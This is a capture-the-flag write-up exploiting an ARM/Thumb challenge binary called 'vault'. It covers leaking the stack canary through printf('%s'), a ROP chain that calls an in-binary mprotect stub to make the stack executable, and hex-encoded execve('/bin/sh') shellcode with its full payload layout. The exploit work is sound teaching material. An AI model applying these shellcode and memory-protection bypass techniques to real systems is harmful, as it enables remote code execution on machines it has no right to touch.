# CTF Pawn PWN #Alpha — vault (32-bit little-endian ARM / Thumb)

## Category
Pwn — cross-architecture (32-bit LE ARM/Thumb, PIE), stack-canary leak via `%s`, return-to-`mprotect` stub + stack shellcode, `execve("/bin/sh")`

## Summary
`vault` (remote `169.58.126.107:5004`) is a **32-bit little-endian ARM (EABI5,
armhf)** binary: dynamically linked, **PIE**, stripped, NX, Partial RELRO, stack
canary. It imports only `printf`, `puts`, `read`, `setvbuf` — no `system` and no
`/bin/sh` — so a ret2libc would need an exact armhf libc. Instead the exploit
abuses a `pop {r3, pc}` gadget plus a **self-contained `mprotect` stub already
present in the binary** to make the stack executable and run Thumb shellcode,
completely avoiding libc.

The binary runs under `qemu-arm` with ASLR disabled: the PIE base is fixed at
`0x40000000` (leaked by the banner `[debug] build id: 0x40000945`, i.e. `main`
at `0x944 | 1`), and the stack is fixed at `buf = 0x3ffffb94`.

`vuln` (Thumb, file offset `0x89a`) allocates a `0x48`-byte frame, sets `r7 = sp`:

```
read(0, r7+4, 65)            # name    (65 into a 64-byte slot -> canary[0] at r7+0x44)
printf("Hello, %s", r7+4)    # leaks canary[1:4] + saved r7
read(0, r7+4, 150)           # message (full control of canary / saved r7 / saved lr)
puts("Message received.")
canary check ([r7+0x44])
epilogue @0x91a: adds r7,#0x48; mov sp,r7; pop {r7, pc}
```

The 65-byte name read overwrites the canary's terminator, so `printf("%s")`
prints the remaining three canary bytes and the saved `r7` before hitting a NUL.
The 150-byte message read then rewrites the canary, saved `r7` and saved `lr`.

### Frame map (relative to `buf = r7+4`)
| Offset | Contents |
|---|---|
| 0..27 | Thumb `execve("/bin/sh", argv, NULL)` shellcode (A = `buf`) |
| 64..67 | stack canary |
| 68..71 | saved `r7` (junk) |
| 72..75 | saved `pc` → `0x40000677` = `pop {r3, pc}` |
| 76..79 | `r3` = `buf` (shellcode address) |
| 80..83 | `0x400009c3` = mprotect stub (Thumb) |

`buf = saved_r7 - 0x4C`, where `saved_r7 = 0x3ffffbe0` is leaked and constant.

### The mprotect stub (file offset `0x9c2`)
This code is part of an in-binary self-decrypting loader, but it is a perfect
`mprotect`-and-jump primitive when entered mid-function:

```
0x9c2: mov r0, r3
0x9c4: movw r1, #0xf000
0x9c8: movt r1, #0xffff
0x9cc: ands r0, r1          ; r0 = r3 & ~0xfff  (page-align)
0x9ce: movs r1, #1
0x9d0: lsls r1, r1, #0xc    ; r1 = 0x1000
0x9d2: movs r2, #7          ; PROT_READ|WRITE|EXEC
0x9d4: movw r7, #0x7d       ; __NR_mprotect
0x9d8: svc #0               ; mprotect(r0, 0x1000, 7)
0x9da: add.w r3, r3, #1
0x9de: bx r3                ; jump to r3 in Thumb mode
```

With `r3 = buf`, the stub `mprotect`s the stack page `0x3ffff000` to RWX and then
`bx`es to `buf`, where the shellcode runs.

### Gadgets used
| Gadget | File off | Runtime (Thumb) |
|---|---|---|
| `pop {r3, pc}` | `0x676` | `0x40000677` |
| mprotect stub (`mov r0,r3` … `bx r3`) | `0x9c2` | `0x400009c3` |
| epilogue `pop {r7, pc}` | `0x91e` | — |

### Shellcode (28 bytes, Thumb)
```
adr r0, binsh      ; r0 = buf+12
adr r1, argv       ; r1 = buf+20
movs r2, #0
movs r7, #11       ; __NR_execve
svc #0
nop
binsh: "/bin/sh\0"
argv:  {binsh, NULL}
```
Bytes: `02a0 04a1 0022 0b27 00df 00bf 2f62 696e 2f73 6800 <p32(buf+12)> 00000000`.
It fits in the 64 bytes before the canary, so it is not clobbered by the canary
or the ROP slots.

## Steps
1. **Recon.** `file vault` → `ELF 32-bit LSB pie executable, ARM, EABI5,
   dynamically linked, interpreter /lib/ld-linux-armhf.so.3, stripped`.
   Imports: `printf`, `puts`, `read`, `setvbuf` only.
2. **Disassemble.** `objdump` decodes in ARM mode; use Capstone in `CS_MODE_THUMB`
   to recover `_start` (`0x594`), `setup` (`0x690`), `decode` (`0x770`),
   `decode_prompts` (`0x7f4`), `vuln` (`0x89a`), `main` (`0x944`), and the
   `mprotect` stub at `0x9c2`.
3. **Leak.** Send `'A'*64 + '\x41'` (65 bytes). The 65th byte overwrites
   `canary[0]`, so `Hello, %s` prints `body = 'A'*64 + 'A' + canary[1:4] +
   saved_r7 + ...`. Recover `canary = 0x00 || body[65:68]` and
   `saved_r7 = u32(body[68:72])`, then `buf = saved_r7 - 0x4C`
   (`0x3ffffbe0 - 0x4C = 0x3ffffb94`).
4. **Build the payload.** Place the 28-byte Thumb `execve` shellcode at
   `msg[0:28]`, the leaked canary at `msg[64:68]`, `pop {r3,pc}` at
   `msg[72:76]`, `r3 = buf` at `msg[76:80]`, and the mprotect stub at
   `msg[80:84]`. Send all 150 bytes at once (TCP_NODELAY).
5. **Trigger.** After the canary check, the epilogue `pop {r7,pc}` jumps to
   `pop {r3,pc}`, which loads `r3 = buf` and jumps to the stub. The stub
   `mprotect`s the stack page RWX and `bx`es to the shellcode, which
   `execve`s `/bin/sh` on the socket.
6. **Flag.** `cat /flag/flag.txt` prints the flag.

### Note on the libc (not used, but identified)
Using the arbitrary-read primitive (re-enter `vuln` at `0x8cc` with
`saved_r7 = target-4`), the libc was fingerprinted as **Debian GLIBC 2.41-11**
(version banner read at `0x3f7843c0`, libc base `0x3f680000`) — but it is a
rebuilt/binNMU variant whose `.text` offsets differ from the snapshot `.deb` by
`0x110–0x200`, so the exact `system`/`/bin/sh` offsets were unreliable. The
mprotect-stub approach sidesteps the libc entirely.

## Reproduce
```bash
# remote (network access to 169.58.126.107:5004 required)
python3 CTF_Pawn/PWN004_alpha/solve.py
# -> [+] FLAG: CTF{3183b60e20b34af6528ff443e52b0445COBE}
```

The solver has no local-execution mode because no `qemu-arm` / armhf libc is
installed on the analysis host; every offset was derived statically from `vault`
plus the remote `%s` leak oracle, and the chain was validated with 5+ fresh
remote runs.

## Flag
`CTF{3183b60e20b34af6528ff443e52b0445COBE}`
